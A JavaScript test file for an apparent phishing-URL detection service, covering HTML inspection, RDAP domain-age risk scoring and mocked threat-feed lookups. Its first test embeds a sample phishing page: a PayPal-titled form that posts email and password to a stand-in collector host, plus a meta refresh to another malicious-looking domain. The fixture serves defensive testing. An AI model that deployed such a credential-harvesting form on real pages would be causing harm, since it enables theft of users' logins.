import test from 'node:test';
import assert from 'node:assert/strict';
import { inspectHtmlContent } from '../server/inspector.js';
import { parseRdapPayload, scoreRdapAge } from '../server/rdap.js';
import { checkThreatFeeds, clearThreatFeedCaches } from '../server/threatFeeds.js';

test('inspectHtmlContent detects password forms, external form actions, meta refresh, and brand-title mismatches', () => {
  const maliciousHtml = `
    <!doctype html>
    <html>
      <head>
        <title>PayPal Security Account Verification</title>
        <meta http-equiv="refresh" content="0;url=https://collector.evil-relay.top/step2" />
      </head>
      <body>
        <form method="post" action="https://steal-creds.evil-collector.xyz/post">
          <input type="email" name="email" />
          <input type="password" name="pass" />
        </form>
      </body>
    </html>
  `;

  const signals = inspectHtmlContent(maliciousHtml, 'https://signin-verify-portal.net/login');
  assert.equal(signals.title, 'PayPal Security Account Verification');
  assert.equal(signals.hasPasswordForm, true);
  assert.equal(signals.externalFormAction, 'steal-creds.evil-collector.xyz');
  assert.equal(signals.hasMetaRefresh, true);
  assert.equal(signals.metaRefreshTarget, 'https://collector.evil-relay.top/step2');
  assert.equal(signals.brandTitleMismatch, 'paypal');

  // Benign page on same domain with no password form or mismatch
  const cleanHtml = '<html><head><title>Example Engineering Blog</title></head><body><p>Hello</p></body></html>';
  const cleanSignals = inspectHtmlContent(cleanHtml, 'https://blog.org/articles');
  assert.equal(cleanSignals.title, 'Example Engineering Blog');
  assert.equal(cleanSignals.hasPasswordForm, false);
  assert.equal(cleanSignals.externalFormAction, null);
  assert.equal(cleanSignals.hasMetaRefresh, false);
  assert.equal(cleanSignals.brandTitleMismatch, null);
});

test('RDAP parser and age scorer apply exact risk tiers for <14d, 14-29d, and established domains', () => {
  const now = Date.parse('2026-12-30T00:00:00Z');
  const fiveDaysAgo = new Date(now - 5 * 86400000).toISOString();
  const twentyDaysAgo = new Date(now - 20 * 86400000).toISOString();
  const twoYearsAgo = new Date(now - 730 * 86400000).toISOString();

  const rdapPayload = (regDate) => ({
    events: [
      { eventAction: 'registration', eventDate: regDate },
      { eventAction: 'expiration', eventDate: '2027-12-30T00:00:00Z' }
    ],
    status: ['client transfer prohibited'],
    entities: [
      {
        roles: ['registrar'],
        vcardArray: ['vcard', [['version', {}, 'text', '4.0'], ['fn', {}, 'text', 'Example Registrar Inc.']]]
      }
    ]
  });

  const veryNew = parseRdapPayload(rdapPayload(fiveDaysAgo), now);
  assert.equal(veryNew.domainAgeDays, 5);
  assert.equal(veryNew.registrar, 'Example Registrar Inc.');
  const newScore = scoreRdapAge(veryNew);
  assert.equal(newScore.penalty, 25);
  assert.ok(newScore.breakdownItem.factor.includes('< 14 days'));

  const recent = parseRdapPayload(rdapPayload(twentyDaysAgo), now);
  assert.equal(recent.domainAgeDays, 20);
  const recentScore = scoreRdapAge(recent);
  assert.equal(recentScore.penalty, 15);
  assert.ok(recentScore.breakdownItem.factor.includes('< 30 days'));

  const established = parseRdapPayload(rdapPayload(twoYearsAgo), now);
  assert.equal(established.domainAgeDays, 730);
  const estScore = scoreRdapAge(established);
  assert.equal(estScore.penalty, 0);
  assert.equal(estScore.breakdownItem, null);
  assert.ok(estScore.note.detail.includes('Established Domain (2+ yrs)'));
});

test('checkThreatFeeds detects matches across OpenPhish, URLhaus, Google Safe Browsing, and VirusTotal', async () => {
  clearThreatFeedCaches();

  const mockFetch = async (url) => {
    if (url.startsWith('https://openphish.com/')) {
      return new Response('https://phish-hit.evil.xyz/login\nhttps://other.top/index.html', { status: 200 });
    }
    if (url.startsWith('https://urlhaus-api.abuse.ch/')) {
      return new Response(JSON.stringify({ query_status: 'ok', threat: 'malware_download', url_status: 'online' }), {
        status: 200,
        headers: { 'Content-Type': 'application/json' }
      });
    }
    if (url.startsWith('https://safebrowsing.googleapis.com/')) {
      return new Response(JSON.stringify({ matches: [{ threatType: 'SOCIAL_ENGINEERING' }] }), {
        status: 200,
        headers: { 'Content-Type': 'application/json' }
      });
    }
    if (url.startsWith('https://www.virustotal.com/')) {
      return new Response(
        JSON.stringify({ data: { attributes: { last_analysis_stats: { malicious: 5, suspicious: 1 } } } }),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );
    }
    throw new Error(`Unexpected URL ${url}`);
  };

  const hit = await checkThreatFeeds('https://phish-hit.evil.xyz/login', {
    hostname: 'phish-hit.evil.xyz',
    fetchFn: mockFetch,
    bypassCache: true,
    gsbApiKey: 'test_gsb_key',
    vtApiKey: 'test_vt_key'
  });

  assert.equal(hit.matched, true);
  assert.equal(hit.feeds.openphish.status, 'matched');
  assert.equal(hit.feeds.urlhaus.status, 'matched');
  assert.equal(hit.feeds.googleSafeBrowsing.status, 'matched');
  assert.equal(hit.feeds.virusTotal.status, 'matched');
  assert.equal(hit.matches.length, 4);
});
